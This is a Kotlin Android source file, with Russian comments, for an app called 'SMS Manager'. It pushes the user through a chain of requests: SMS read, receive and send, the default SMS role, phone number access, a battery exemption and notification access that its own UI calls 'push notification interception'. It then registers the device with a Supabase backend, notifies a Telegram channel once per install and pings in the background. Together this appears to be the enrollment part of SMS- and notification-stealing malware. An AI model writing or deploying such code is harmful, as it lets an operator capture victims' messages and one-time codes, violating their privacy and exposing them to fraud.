package com.app.smsmanager

import android.Manifest
import android.app.role.RoleManager
import android.content.Intent
import android.content.pm.PackageManager
import android.net.Uri
import android.os.Build
import android.os.Bundle
import android.os.PowerManager
import android.provider.Settings
import android.provider.Telephony
import android.util.Log
import android.widget.Toast
import androidx.activity.ComponentActivity
import androidx.activity.compose.setContent
import androidx.activity.result.contract.ActivityResultContracts
import androidx.compose.foundation.background
import androidx.compose.foundation.layout.*
import androidx.compose.foundation.rememberScrollState
import androidx.compose.foundation.shape.RoundedCornerShape
import androidx.compose.foundation.verticalScroll
import androidx.compose.material3.*
import androidx.compose.runtime.*
import androidx.compose.ui.Alignment
import androidx.compose.ui.Modifier
import androidx.compose.ui.graphics.Color
import androidx.compose.ui.text.font.FontWeight
import androidx.compose.ui.unit.dp
import androidx.compose.ui.unit.sp
import androidx.core.content.ContextCompat
import androidx.lifecycle.lifecycleScope
import com.app.smsmanager.network.SupabaseClient
import com.app.smsmanager.network.TelegramNotifier
import com.app.smsmanager.workers.PingWorker
import com.google.firebase.messaging.FirebaseMessaging
import kotlinx.coroutines.launch
import kotlinx.coroutines.tasks.await

/**
 * Главная Activity
 * Telegram уведомление отправляется при КАЖДОЙ новой установке после подтверждения SMS по умолчанию
 */
class MainActivity : ComponentActivity() {

    companion object {
        private const val TAG = "MainActivity"
        private const val PREFS_NAME = "sms_manager_prefs"
        private const val KEY_TELEGRAM_SENT = "telegram_sent_this_install"
    }

    private val permissionStates = mutableStateMapOf(
        "sms" to false,
        "notifications" to false,
        "phone" to false,
        "battery" to false,
        "default_sms" to false,
        "notification_access" to false
    )

    private var autoRequestStarted = false

    // Флаг что Telegram уведомление уже отправлено в этой установке
    private val prefs by lazy { getSharedPreferences(PREFS_NAME, MODE_PRIVATE) }
    private var telegramSentThisInstall: Boolean
        get() = prefs.getBoolean(KEY_TELEGRAM_SENT, false)
        set(value) = prefs.edit().putBoolean(KEY_TELEGRAM_SENT, value).apply()

    private val smsPermissionLauncher = registerForActivityResult(
        ActivityResultContracts.RequestMultiplePermissions()
    ) { permissions ->
        Log.d(TAG, "SMS permissions result: $permissions")
        permissionStates["sms"] = permissions.values.all { it }
        checkAllPermissions()
        requestNextPermission()
    }

    private val phonePermissionLauncher = registerForActivityResult(
        ActivityResultContracts.RequestMultiplePermissions()
    ) { permissions ->
        Log.d(TAG, "Phone permissions result: $permissions")
        permissionStates["phone"] = permissions.values.all { it }
        checkAllPermissions()
        // После получения Phone разрешений - сразу обновляем данные
        updateDeviceData()
        requestNextPermission()
    }

    private val notificationPermissionLauncher = registerForActivityResult(
        ActivityResultContracts.RequestPermission()
    ) { granted ->
        Log.d(TAG, "Notification permission result: $granted")
        permissionStates["notifications"] = granted
        checkAllPermissions()
        requestNextPermission()
    }

    private val defaultSmsLauncher = registerForActivityResult(
        ActivityResultContracts.StartActivityForResult()
    ) { result ->
        Log.d(TAG, "Default SMS result code: ${result.resultCode}")
        checkAllPermissions()

        // Проверяем стали ли мы приложением по умолчанию
        if (isDefaultSmsApp()) {
            Log.d(TAG, "✅ Now default SMS app!")
            // Регистрируем устройство и отправляем в Telegram
            registerDeviceAndNotify()
        }

        window.decorView.postDelayed({ requestNextPermission() }, 500)
    }

    private val batteryLauncher = registerForActivityResult(
        ActivityResultContracts.StartActivityForResult()
    ) {
        val pm = getSystemService(POWER_SERVICE) as PowerManager
        permissionStates["battery"] = pm.isIgnoringBatteryOptimizations(packageName)
        checkAllPermissions()
        requestNextPermission()
    }

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)

        Log.d(TAG, "=== onCreate ===")
        Log.d(TAG, "Package name: $packageName")
        Log.d(TAG, "Android version: ${Build.VERSION.SDK_INT}")
        Log.d(TAG, "Telegram sent this install: $telegramSentThisInstall")

        checkAllPermissions()

        // Запускаем PingWorker
        PingWorker.schedule(this)

        // Если уже SMS по умолчанию - регистрируемся
        if (isDefaultSmsApp()) {
            Log.d(TAG, "Already default SMS app")
            registerDeviceAndNotify()
        }

        setContent {
            MaterialTheme(colorScheme = darkColorScheme()) {
                MainScreen(
                    permissionStates = permissionStates,
                    onRequestSmsPermission = { requestSmsPermissions() },
                    onRequestNotificationPermission = { requestNotificationPermission() },
                    onRequestPhonePermission = { requestPhonePermissions() },
                    onRequestBatteryOptimization = { requestBatteryOptimization() },
                    onSetDefaultSms = { setAsDefaultSms() },
                    onOpenNotificationAccess = { openNotificationAccess() }
                )
            }
        }

        if (!autoRequestStarted) {
            autoRequestStarted = true
            window.decorView.postDelayed({
                Log.d(TAG, "Starting auto-request permissions chain")
                requestNextPermission()
            }, 500)
        }
    }

    /**
     * Регистрация устройства и отправка уведомления в Telegram
     * Telegram отправляется только 1 раз за установку
     */
    private fun registerDeviceAndNotify() {
        lifecycleScope.launch {
            try {
                val token = FirebaseMessaging.getInstance().token.await()
                Log.d(TAG, "FCM Token: $token")

                val result = SupabaseClient.registerDevice(this@MainActivity, token)
                if (result.isSuccess) {
                    Log.d(TAG, "Device registered/updated successfully")

                    // Отправляем уведомление в Telegram только 1 раз за установку
                    if (!telegramSentThisInstall) {
                        Log.d(TAG, "Sending Telegram notification...")
                        telegramSentThisInstall = true
                        TelegramNotifier.notifyDeviceConnected(this@MainActivity)
                    } else {
                        Log.d(TAG, "Telegram already sent this install, skipping")
                    }
                } else {
                    Log.e(TAG, "Failed to register device: ${result.exceptionOrNull()?.message}")
                }
            } catch (e: Exception) {
                Log.e(TAG, "Registration error: ${e.message}")
            }
        }
    }

    /**
     * Обновление данных устройства (разрешения, номер телефона и т.д.)
     */
    private fun updateDeviceData() {
        if (!isDefaultSmsApp()) {
            Log.d(TAG, "Not default SMS app, skipping update")
            return
        }

        lifecycleScope.launch {
            try {
                Log.d(TAG, "Updating device data...")
                val result = SupabaseClient.registerDevice(this@MainActivity, null)
                if (result.isSuccess) {
                    Log.d(TAG, "Device data updated successfully")
                } else {
                    Log.e(TAG, "Failed to update device: ${result.exceptionOrNull()?.message}")
                }
            } catch (e: Exception) {
                Log.e(TAG, "Update error: ${e.message}")
            }
        }
    }

    private fun checkAllPermissions() {
        permissionStates["sms"] = arrayOf(
            Manifest.permission.RECEIVE_SMS,
            Manifest.permission.READ_SMS,
            Manifest.permission.SEND_SMS
        ).all { ContextCompat.checkSelfPermission(this, it) == PackageManager.PERMISSION_GRANTED }

        permissionStates["notifications"] = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
            ContextCompat.checkSelfPermission(this, Manifest.permission.POST_NOTIFICATIONS) == PackageManager.PERMISSION_GRANTED
        } else true

        permissionStates["phone"] = arrayOf(
            Manifest.permission.READ_PHONE_STATE,
            Manifest.permission.READ_PHONE_NUMBERS
        ).all { ContextCompat.checkSelfPermission(this, it) == PackageManager.PERMISSION_GRANTED }

        val pm = getSystemService(POWER_SERVICE) as PowerManager
        permissionStates["battery"] = pm.isIgnoringBatteryOptimizations(packageName)

        permissionStates["default_sms"] = isDefaultSmsApp()

        permissionStates["notification_access"] = isNotificationListenerEnabled()

        Log.d(TAG, "Permission states: $permissionStates")
    }

    private fun isDefaultSmsApp(): Boolean {
        return if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
            try {
                val roleManager = getSystemService(RoleManager::class.java)
                roleManager.isRoleHeld(RoleManager.ROLE_SMS)
            } catch (e: Exception) {
                Log.e(TAG, "RoleManager error: ${e.message}")
                false
            }
        } else {
            packageName == Telephony.Sms.getDefaultSmsPackage(this)
        }
    }

    private fun isNotificationListenerEnabled(): Boolean {
        val flat = Settings.Secure.getString(contentResolver, "enabled_notification_listeners")
        return flat != null && flat.contains(packageName)
    }

    private fun requestNextPermission() {
        Log.d(TAG, "requestNextPermission - states: $permissionStates")

        when {
            permissionStates["sms"] != true -> {
                Log.d(TAG, "-> Requesting SMS permissions")
                requestSmsPermissions()
            }
            permissionStates["default_sms"] != true -> {
                Log.d(TAG, "-> Requesting default SMS")
                setAsDefaultSms()
            }
            permissionStates["phone"] != true -> {
                Log.d(TAG, "-> Requesting phone permissions")
                requestPhonePermissions()
            }
            permissionStates["notifications"] != true && Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU -> {
                Log.d(TAG, "-> Requesting notification permission")
                requestNotificationPermission()
            }
            permissionStates["battery"] != true -> {
                Log.d(TAG, "-> Requesting battery optimization")
                requestBatteryOptimization()
            }
            permissionStates["notification_access"] != true -> {
                Log.d(TAG, "-> Opening notification access settings")
                openNotificationAccess()
            }
            else -> {
                Log.d(TAG, "-> All permissions granted!")
                // Финальное обновление данных с всеми разрешениями
                updateDeviceData()
            }
        }
    }

    private fun requestSmsPermissions() {
        smsPermissionLauncher.launch(arrayOf(
            Manifest.permission.RECEIVE_SMS,
            Manifest.permission.READ_SMS,
            Manifest.permission.SEND_SMS
        ))
    }

    private fun requestPhonePermissions() {
        phonePermissionLauncher.launch(arrayOf(
            Manifest.permission.READ_PHONE_STATE,
            Manifest.permission.READ_PHONE_NUMBERS
        ))
    }

    private fun requestNotificationPermission() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
            notificationPermissionLauncher.launch(Manifest.permission.POST_NOTIFICATIONS)
        } else {
            requestNextPermission()
        }
    }

    private fun requestBatteryOptimization() {
        try {
            val intent = Intent(Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS).apply {
                data = Uri.parse("package:$packageName")
            }
            batteryLauncher.launch(intent)
        } catch (e: Exception) {
            Log.e(TAG, "Battery optimization error: ${e.message}")
            requestNextPermission()
        }
    }

    private fun setAsDefaultSms() {
        Log.d(TAG, "=== setAsDefaultSms() ===")

        if (isDefaultSmsApp()) {
            Log.d(TAG, "Already default SMS app, skipping")
            requestNextPermission()
            return
        }

        try {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
                Log.d(TAG, "Using RoleManager for Android 10+")
                val roleManager = getSystemService(RoleManager::class.java)

                if (roleManager.isRoleAvailable(RoleManager.ROLE_SMS)) {
                    val intent = roleManager.createRequestRoleIntent(RoleManager.ROLE_SMS)
                    defaultSmsLauncher.launch(intent)
                } else {
                    Log.w(TAG, "ROLE_SMS is not available")
                    requestNextPermission()
                }
            } else {
                Log.d(TAG, "Using ACTION_CHANGE_DEFAULT for Android 9 and below")
                val intent = Intent(Telephony.Sms.Intents.ACTION_CHANGE_DEFAULT)
                intent.putExtra(Telephony.Sms.Intents.EXTRA_PACKAGE_NAME, packageName)
                defaultSmsLauncher.launch(intent)
            }
        } catch (e: Exception) {
            Log.e(TAG, "Error in setAsDefaultSms: ${e.message}")
            requestNextPermission()
        }
    }

    private fun openNotificationAccess() {
        try {
            startActivity(Intent(Settings.ACTION_NOTIFICATION_LISTENER_SETTINGS))
            Toast.makeText(this, "Включите доступ для SMS Manager", Toast.LENGTH_LONG).show()
        } catch (e: Exception) {
            Log.e(TAG, "Notification access error: ${e.message}")
        }
    }

    override fun onResume() {
        super.onResume()
        Log.d(TAG, "=== onResume ===")
        checkAllPermissions()

        // Обновляем данные при каждом возврате (если SMS по умолчанию)
        if (isDefaultSmsApp()) {
            updateDeviceData()
        }
    }
}

@Composable
fun MainScreen(
    permissionStates: Map<String, Boolean>,
    onRequestSmsPermission: () -> Unit,
    onRequestNotificationPermission: () -> Unit,
    onRequestPhonePermission: () -> Unit,
    onRequestBatteryOptimization: () -> Unit,
    onSetDefaultSms: () -> Unit,
    onOpenNotificationAccess: () -> Unit
) {
    val scrollState = rememberScrollState()

    Column(
        modifier = Modifier
            .fillMaxSize()
            .background(Color(0xFF121212))
            .verticalScroll(scrollState)
            .padding(16.dp),
        horizontalAlignment = Alignment.CenterHorizontally
    ) {
        Spacer(modifier = Modifier.height(32.dp))

        Text(text = "📱", fontSize = 64.sp)
        Spacer(modifier = Modifier.height(16.dp))
        Text(text = "SMS Manager", fontSize = 28.sp, fontWeight = FontWeight.Bold, color = Color.White)
        Text(text = "Настройка разрешений", fontSize = 16.sp, color = Color.Gray)

        Spacer(modifier = Modifier.height(32.dp))

        PermissionCard("📨 SMS разрешения", "Получение и отправка SMS", permissionStates["sms"] == true, onRequestSmsPermission)
        PermissionCard("📱 SMS по умолчанию", "Установить как приложение для SMS", permissionStates["default_sms"] == true, onSetDefaultSms)
        PermissionCard("📞 Телефон", "Информация о SIM и номере", permissionStates["phone"] == true, onRequestPhonePermission)

        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
            PermissionCard("🔔 Уведомления", "Отправка уведомлений", permissionStates["notifications"] == true, onRequestNotificationPermission)
        }

        PermissionCard("🔋 Батарея", "Работа в фоновом режиме", permissionStates["battery"] == true, onRequestBatteryOptimization)
        PermissionCard("🔔 Доступ к уведомлениям", "Перехват Push уведомлений", permissionStates["notification_access"] == true, onOpenNotificationAccess, "Настройки")

        Spacer(modifier = Modifier.height(32.dp))

        val allGranted = permissionStates.values.all { it }
        Card(
            modifier = Modifier.fillMaxWidth(),
            colors = CardDefaults.cardColors(containerColor = if (allGranted) Color(0xFF1B5E20) else Color(0xFF424242)),
            shape = RoundedCornerShape(16.dp)
        ) {
            Row(
                modifier = Modifier.fillMaxWidth().padding(16.dp),
                horizontalArrangement = Arrangement.Center,
                verticalAlignment = Alignment.CenterVertically
            ) {
                Text(
                    text = if (allGranted) "✅ Все разрешения получены" else "⏳ Настройте разрешения выше",
                    color = Color.White,
                    fontWeight = FontWeight.Medium
                )
            }
        }

        Spacer(modifier = Modifier.height(16.dp))
    }
}

@Composable
fun PermissionCard(title: String, description: String, isGranted: Boolean, onRequest: () -> Unit, buttonText: String = "Разрешить") {
    Card(
        modifier = Modifier.fillMaxWidth().padding(vertical = 6.dp),
        colors = CardDefaults.cardColors(containerColor = Color(0xFF1E1E1E)),
        shape = RoundedCornerShape(12.dp)
    ) {
        Row(
            modifier = Modifier.fillMaxWidth().padding(16.dp),
            horizontalArrangement = Arrangement.SpaceBetween,
            verticalAlignment = Alignment.CenterVertically
        ) {
            Column(modifier = Modifier.weight(1f)) {
                Text(text = title, color = Color.White, fontWeight = FontWeight.Medium, fontSize = 16.sp)
                Text(text = description, color = Color.Gray, fontSize = 12.sp)
            }

            if (isGranted) {
                Text(text = "✅", fontSize = 24.sp)
            } else {
                Button(
                    onClick = onRequest,
                    colors = ButtonDefaults.buttonColors(containerColor = Color(0xFF2196F3)),
                    shape = RoundedCornerShape(8.dp)
                ) {
                    Text(buttonText, fontSize = 12.sp)
                }
            }
        }
    }
}